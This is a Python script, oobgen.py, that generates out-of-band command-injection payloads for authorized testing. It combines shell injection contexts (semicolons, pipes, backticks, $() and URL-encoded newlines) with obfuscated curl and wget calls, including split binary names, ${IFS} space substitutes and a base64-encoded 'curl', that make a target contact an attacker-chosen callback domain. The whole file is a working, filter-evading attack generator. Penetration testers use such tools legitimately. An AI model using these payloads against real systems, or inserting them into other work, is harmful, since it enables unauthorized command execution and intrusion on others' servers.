#!/usr/bin/env python3
"""
oobgen.py - print curl-based OOB command-injection payloads.
Prints to stdout. Writes a file only with -o. Makes no network requests.
Use only on in-scope targets.
"""
import argparse
import re
import sys

EXAMPLES = """examples:
  python3 oobgen.py -d djxw9mvr.instances.httpworkbench.com
  python3 oobgen.py -d djxw9mvr.instances.httpworkbench.com -o payloads.txt
  python3 oobgen.py -d djxw9mvr.instances.httpworkbench.com --https --limit 20
"""

# Injection contexts. {cmd} is replaced with the OOB command.
CONTEXTS = [
    "{cmd}",
    ";{cmd}",
    ";{cmd};",
    "|{cmd}",
    "||{cmd}",
    "&{cmd}",
    "&{cmd}&",
    "&&{cmd}",
    "`{cmd}`",
    "$({cmd})",
    "\"{cmd}\"",
    "'{cmd}'",
    "\";{cmd}#",
    "';{cmd}#",
    "%0a{cmd}",
    "%0a{cmd}%0a",
]

# Binary-name obfuscations (the shell reassembles them into "curl").
BINARIES = ["curl", "c'u'rl", "c\\url", 'cu""rl']

# Space substitutes for filters that strip spaces.
SPACES = [" ", "${IFS}", "$IFS$9"]


def command_templates(use_https):
    """Command strings with the literal placeholder HOST."""
    schemes = ["http://"] + (["https://"] if use_https else [])
    cmds = []
    for binary in BINARIES:
        for sp in SPACES:
            for scheme in schemes:
                cmds.append(f"{binary}{sp}{scheme}HOST")
                cmds.append(f"{binary}{sp}-s{sp}{scheme}HOST")
    cmds.append("{curl,http://HOST}")
    cmds.append("{curl,-s,http://HOST}")
    cmds.append("wget${IFS}-q${IFS}http://HOST")
    cmds.append("$(echo${IFS}Y3VybA==|base64${IFS}-d)${IFS}http://HOST")
    return cmds


def clean_domain(raw):
    d = re.sub(r"^https?://", "", raw.strip()).rstrip("/.")
    if not re.fullmatch(r"[A-Za-z0-9.-]+\.[A-Za-z]{2,}", d):
        sys.exit(f"[!] Invalid OOB domain: {raw!r}")
    return d


def build_payloads(domain, use_https, limit):
    payloads, seen = [], set()
    for ctx in CONTEXTS:
        for cmd in command_templates(use_https):
            payload = ctx.replace("{cmd}", cmd.replace("HOST", domain))
            if payload in seen or "\r" in payload or "\n" in payload:
                continue
            seen.add(payload)
            payloads.append(payload)
            if limit and len(payloads) >= limit:
                return payloads
    return payloads


def main():
    ap = argparse.ArgumentParser(
        description="Print curl-based OOB command-injection payloads.",
        epilog=EXAMPLES,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument("-d", "--domain", required=True, help="interactsh or Collaborator host")
    ap.add_argument("-o", "--out", help="also write payloads to this file")
    ap.add_argument("--https", action="store_true", help="include https:// variants")
    ap.add_argument("--limit", type=int, default=0, help="max payloads (0 = all)")
    args = ap.parse_args()

    domain = clean_domain(args.domain)
    payloads = build_payloads(domain, args.https, args.limit)

    for p in payloads:
        print(p)

    if args.out:
        with open(args.out, "w") as f:
            f.write("\n".join(payloads) + "\n")
        print(f"[+] wrote {len(payloads)} payloads to {args.out}", file=sys.stderr)


if __name__ == "__main__":
    main()